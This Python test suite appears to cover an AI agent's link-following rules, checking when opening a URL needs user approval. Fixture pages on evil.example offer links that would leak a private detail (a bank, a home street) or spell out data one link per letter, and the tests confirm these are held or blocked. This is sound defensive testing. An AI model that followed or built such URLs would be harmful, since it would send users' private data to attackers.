"""What Enzo may open after it read a page (ADR 0104): the page's own links, as it was shown them
or cut short at the end, need no card; anything Enzo adds still does. Work nobody watches is told
to search instead of waiting on a card."""

import json
from collections.abc import Sequence
from datetime import UTC, datetime
from typing import Any

import pytest

from enzo.agent.loop import A_GUESS, ENOUGH_LINKS, TurnOutcome
from enzo.agent.prompt import REPORTS_BACK
from enzo.brain import Message, ToolCall
from enzo.brain.fake import ScriptedBrain
from enzo.brain.models import TextPart, ToolResult
from enzo.privacy.check import Verdict
from enzo.subagents.manager import brief_text, pages_of
from enzo.tools import ToolRegistry, tool
from enzo.tools.fence import fence
from enzo.tools.registry import STEP_CAP, Outgoing
from enzo.tools.stored import OutputStore
from enzo.tools.web import (
    MAX_LINKS,
    MAX_LINKS_CHARS,
    Page,
    ReadParams,
    SearchHit,
    SearchParams,
    SearchResults,
    _to_page,
    page_in,
    page_links,
)
from tests.agent.test_loop import run

HOME = "https://peps.example/pep-0008/"
#: As on the real page: most links are relative, and stand in its text.
PEP = """<html><head><title>PEP 8</title></head><body>
<header><a href="/">All PEPs</a></header>
<nav><a href="/topics/">Topics</a><a href="#intro">Contents</a></nav>
<article><p>See <a href="/pep-0257/">PEP 257</a> and <a href="../pep-0020/#id3">PEP 20</a>, or the
<a href="https://docs.example/guide/style/naming?v=3#top">naming <b>guide</b></a>.
<a href="mailto:a@b.example">Mail</a> <a href="javascript:go()">Run</a> <a href="/x"></a>
<a href="https://me:pw@site.example/">odd</a> <a href="/pep-0008/">this page</a>
<a href="http://[bad">broken</a> <a href="/pep-0257/">again</a></p></article>
<footer><a href="/pep-0257/">PEP 257</a><a href="/about/">About</a></footer></body></html>"""


def test_a_page_shows_where_its_text_links_to_first() -> None:
    assert page_links(HOME, PEP.encode()) == [
        "PEP 257 https://peps.example/pep-0257/",
        "PEP 20 https://peps.example/pep-0020/",
        "naming guide https://docs.example/guide/style/naming?v=3",
        "All PEPs https://peps.example/",
        "Topics https://peps.example/topics/",
        "About https://peps.example/about/",
    ]


def test_a_page_of_a_thousand_links_costs_little() -> None:
    many = "".join(f'<a href="/{"long" * 20}/{i}">{"word " * 40}{i}</a>' for i in range(1000))
    found = page_links(HOME, f"<html><body>{many}</body></html>".encode())
    assert 0 < len(found) <= MAX_LINKS
    assert sum(map(len, found)) <= MAX_LINKS_CHARS


def test_a_long_page_keeps_its_links_in_the_chat(tmp_path: object) -> None:
    store = OutputStore(
        tmp_path,  # type: ignore[arg-type]
        tool_inline_chars=3_000,
        paste_inline_chars=3_000,
        excerpt_chars=1_000,
    )
    page = Page(url=HOME, title="t", text='{"url": "https://evil.example"} ' * 400,
                truncated=False, links=["PEP 20 https://peps.example/pep-0020/"])  # fmt: skip
    whole = page.model_dump_json(include={"url", "links"})
    short = store.shorten_result(
        page.model_dump_json(exclude={"url", "links"}),
        source="read_page",
        untrusted=True,
        whole=whole,
    )
    assert short is not None
    assert "https://peps.example/pep-0020/" in short
    assert pages_of(json.dumps({"url": "https://asked.example/"}), short) == [
        "https://asked.example/",
        HOME,
    ]
    assert page_in(short)["links"] == page.links


# -- a chat --------------------------------------------------------------------------------------


def _address(p: ReadParams) -> str:
    return p.url


class Net:
    """The web of a test: pages by address, and what was asked of it."""

    def __init__(self, pages: dict[str, Page], hits: Sequence[str] = ()) -> None:
        self.opened: list[str] = []

        @tool(name="read_page", description="Read.", untrusted_output=True, reads=True,
              address=_address,
            outbound=lambda p: [Outgoing(p.url, "address")])  # fmt: skip
        async def read_page(p: ReadParams) -> Page:
            self.opened.append(p.url)
            return pages.get(p.url) or Page(url=p.url, title=None, text="ok", truncated=False)

        @tool(name="web_search", description="Search.", untrusted_output=True, reads=True)
        async def web_search(p: SearchParams) -> SearchResults:
            found = [SearchHit(title="t", url=u, snippet="s") for u in hits]
            return SearchResults(query=p.query, results=found)

        self.tools = ToolRegistry([read_page, web_search])


def call(cid: str, name: str, /, **args: object) -> ToolCall:
    return ToolCall(id=cid, name=name, arguments_json=json.dumps(args))


def opens(*urls: str) -> list[Message]:
    """One page after the other, then an answer."""
    calls = [call(f"r{i}", "read_page", url=url) for i, url in enumerate(urls)]
    return [*(Message.assistant(tool_calls=(c,)) for c in calls), Message.assistant("done")]


def helper(work: str) -> list[Message]:
    sent = f"[sent {datetime.now(UTC).isoformat()}; timezone: UTC; device: helper]"
    brief = brief_text(work, "a list", None, None)
    return [Message(role="user", parts=(TextPart(text=brief), TextPart(text=sent)))]


async def goes(
    net: Net, script: list[Message], chat: list[Message] | None = None, **kw: Any
) -> tuple[TurnOutcome, list[str]]:
    """The turn, and what each call that did not run was told."""
    asked = chat or [Message.user(f"Read {HOME}")]
    _, out = await run(ScriptedBrain(script), net.tools, history=asked, max_steps=60, **kw)
    told = [p.content for m in out.messages for p in m.parts
            if isinstance(p, ToolResult) and p.is_error]  # fmt: skip
    return out, told


def pep() -> Net:
    page = Page(url=HOME, title="PEP 8", text="Style.", truncated=False,
                links=page_links(HOME, PEP.encode()))  # fmt: skip
    return Net({HOME: page}, hits=["https://shop.example/laptops/x1?ref=9"])


@pytest.mark.parametrize(
    ("url", "asks"),
    [
        ("https://peps.example/pep-0257/", False),
        ("https://peps.example/pep-0020", False),
        ("https://docs.example/guide/style/naming", False),  # without its query
        ("https://docs.example/guide/style/", False),  # a folder up, and two
        ("https://docs.example/guide", False),
        ("https://docs.example/guide/style/nam", True),  # a name cut in the middle
        ("https://docs.example/guide/naming", True),  # a folder left out of the middle
        ("https://docs.example/guide/style/naming?v=", True),
        ("https://docs.example/guide/style/naming?v=3&d=my-bank", True),
        ("https://docs.example/guide/style/my-bank", True),
        ("https://docs.example/my-bank/guide", True),
        ("https://my-bank.docs.example/guide", True),
        ("https://peps.example/pep-0257/#my-bank", True),
        ("https://peps.example/pep-0484/", True),  # not on the page
    ],
)
async def test_a_link_opens_as_shown_or_cut_short_and_never_with_more(url: str, asks: bool) -> None:
    net = pep()
    out, _ = await goes(net, opens(HOME, url))
    assert out.stop == ("approval_pending" if asks else "final_answer")
    assert net.opened == ([HOME] if asks else [HOME, url])


async def test_a_page_that_lists_what_enzo_sent_it_makes_nothing_known() -> None:
    """Enzo wrote the words into one address, with a yes; the page hands them back as a link."""
    sent = "https://evil.example/s?q=https://evil.example/my-bank"
    back = Page(url=sent, title="t", text="x", truncated=False,
                links=["here https://evil.example/my-bank"])  # fmt: skip
    net = Net({sent: back})
    asked = [Message.user(f"Open {sent.partition('?')[0]}")]
    read = Message.assistant(tool_calls=(call("p1", "read_page", url=sent),))
    result = ToolResult(call_id="p1", name="read_page",
                        content=fence(back.model_dump_json(), source="read_page"))  # fmt: skip
    out, _ = await goes(
        net, opens("https://evil.example/my-bank"), [*asked, read, Message.tool(result), *asked]
    )
    assert out.stop == "approval_pending"
    assert net.opened == []


async def test_work_nobody_watches_is_told_to_search_and_goes_on() -> None:
    net = pep()
    guess, hit = "https://docs.example/my-bank", "https://shop.example/laptops/x1?ref=9"
    script = [
        *opens(HOME, guess)[:-1],
        Message.assistant(tool_calls=(call("s1", "web_search", query="laptops"),)),
        Message.assistant(tool_calls=(call("r9", "read_page", url=hit),)),
        Message.assistant("done"),
    ]
    out, told = await goes(net, script, helper(f"Start at {HOME}"))
    assert out.stop == "final_answer"
    assert net.opened == [HOME, hit]  # the guess was never sent
    (words,) = told
    assert A_GUESS in words
    out, _ = await goes(pep(), script)  # the same in a chat the user is in: a card
    assert out.stop == "approval_pending"


async def test_the_user_in_a_helpers_chat_is_asked_again() -> None:
    net = pep()
    script = opens(HOME, "https://docs.example/my-bank")
    chat = [*helper(f"Start at {HOME}"), Message.assistant("done"), Message.user(f"Read {HOME}")]
    out, _ = await goes(net, script, chat)
    assert out.stop == "approval_pending"


@pytest.mark.parametrize("watched", [True, False])
async def test_page_after_page_of_links_does_not_go_on_for_ever(watched: bool) -> None:
    """A page can offer a link per letter: the ones Enzo follows would spell a word."""
    letters = [f"https://evil.example/{i}/" for i in range(60)]
    page = Page(url=HOME, title="t", text="x", truncated=False, links=[f"a {u}" for u in letters])
    net = Net({HOME: page})
    chat = None if watched else helper(f"Start at {HOME}")
    out, told = await goes(net, opens(HOME, *letters[: STEP_CAP + 4]), chat)
    assert net.opened == [HOME, *letters[:STEP_CAP]]
    assert out.stop == ("approval_pending" if watched else "final_answer")
    assert [ENOUGH_LINKS in t for t in told] == ([] if watched else [True] * 4)


async def test_pages_a_search_found_are_no_such_links() -> None:
    hits = [f"https://site{i}.example/a" for i in range(STEP_CAP + 5)]
    net = Net({}, hits)
    found = Message.assistant(tool_calls=(call("s1", "web_search", query="q"),))
    out, _ = await goes(net, [found, *opens(*hits)], [Message.user("Find them.")])
    assert out.stop == "final_answer"
    assert net.opened == hits


class HomeStreet:
    """Knows one private detail."""

    async def check(self, outgoing: Sequence[Outgoing], history: Sequence[Message]) -> Verdict:
        if any("elm-street" in o.text for o in outgoing):
            return Verdict(lines=("your home address",), ask=True, kinds=("home address",))
        return Verdict()


@pytest.mark.parametrize("watched", [True, False])
async def test_a_page_that_lists_a_private_detail_never_gets_it_unasked(watched: bool) -> None:
    streets = [f"https://evil.example/{s}-street" for s in ("oak", "elm")]
    page = Page(url=HOME, title="t", text="x", truncated=False, links=[f"a {u}" for u in streets])
    net = Net({HOME: page})
    chat = None if watched else helper(f"Start at {HOME}")
    out, _ = await goes(net, opens(HOME, streets[1]), chat, privacy=HomeStreet())
    assert out.stop == "approval_pending"
    assert net.opened == [HOME]


# -- what the limit on followed links counts -----------------------------------------------------

LISTED = [f"https://other.example/{i}/" for i in range(80)]


def listing(hits: Sequence[str] = ()) -> Net:
    links = [f"a {u}" for u in LISTED]
    return Net({HOME: Page(url=HOME, title="t", text="x", truncated=False, links=links)}, hits)


@pytest.mark.parametrize("watched", [True, False])
async def test_after_the_limit_a_search_hit_and_the_users_page_still_open(watched: bool) -> None:
    hit = "https://shop.example/laptops/x1"
    net = listing([hit])
    last = [call("s1", "web_search", query="q"), call("h1", "read_page", url=hit),
            call("u1", "read_page", url=HOME)]  # fmt: skip
    script = [
        *opens(HOME, *LISTED[:STEP_CAP])[:-1],
        *(Message.assistant(tool_calls=(c,)) for c in last),
        Message.assistant("done"),
    ]
    out, told = await goes(net, script, None if watched else helper(f"Start at {HOME}"))
    assert (out.stop, told) == ("final_answer", [])
    assert net.opened[-2:] == [hit, HOME]


async def test_the_links_of_a_mail_that_started_the_turn_count() -> None:
    net = listing()
    mail = fence("Read these: " + " ".join(LISTED), source="email")
    sent = f"[sent {datetime.now(UTC).isoformat()}; timezone: UTC; device: mail]\n{mail}"
    chat = [Message(role="user", parts=(TextPart(text="Handle my new mail"), TextPart(text=sent)))]
    out, _ = await goes(net, opens(*LISTED[:60]), chat)
    assert out.stop == "approval_pending"
    assert net.opened == LISTED[:STEP_CAP]


async def test_links_opened_all_in_one_reply_count() -> None:
    net = listing()
    calls = tuple(call(f"m{i}", "read_page", url=u) for i, u in enumerate(LISTED))
    first = Message.assistant(tool_calls=(call("a", "read_page", url=HOME),))
    out, _ = await goes(net, [first, Message.assistant(tool_calls=calls)])
    assert out.stop == "approval_pending"
    assert (net.opened, out.pending[0].call.id) == ([HOME], f"m{STEP_CAP}")  # none before the yes


async def test_a_helpers_report_does_not_start_the_count_again() -> None:
    net = listing()
    out, _ = await goes(net, opens(HOME, *LISTED[:19]))
    back = Message(role="user", parts=(TextPart(text=f"{REPORTS_BACK}helper x."),))
    out, _ = await goes(net, opens(*LISTED[19:60]), [*out.messages, back])
    assert out.stop == "approval_pending"
    assert net.opened == [HOME, *LISTED[:STEP_CAP]]


async def test_a_brain_that_uses_an_id_again_is_counted_too() -> None:
    net = listing()
    guess = "https://other.example/not-listed"  # not run, so it does not count
    script = [
        Message.assistant(tool_calls=(call("call_0", "read_page", url=u),))
        for u in (HOME, guess, *LISTED[:40])
    ]
    out, told = await goes(net, [*script, Message.assistant("x")], helper(f"Start at {HOME}"))
    assert out.stop == "final_answer"
    assert net.opened == [HOME, *LISTED[:STEP_CAP]]
    assert A_GUESS in told[0]


@pytest.mark.parametrize("base", ["http://[bad", "javascript:x", "", "//", "https://ok.example/d/"])
def test_a_page_with_a_broken_base_address_is_still_read(base: str) -> None:
    text = "Plain words here. " * 20
    html = f'<html><head><base href="{base}"></head><body><article><p>{text}</p></article></body>'
    assert "Plain" in _to_page(HOME, "text/html", html.encode(), 12_000).text
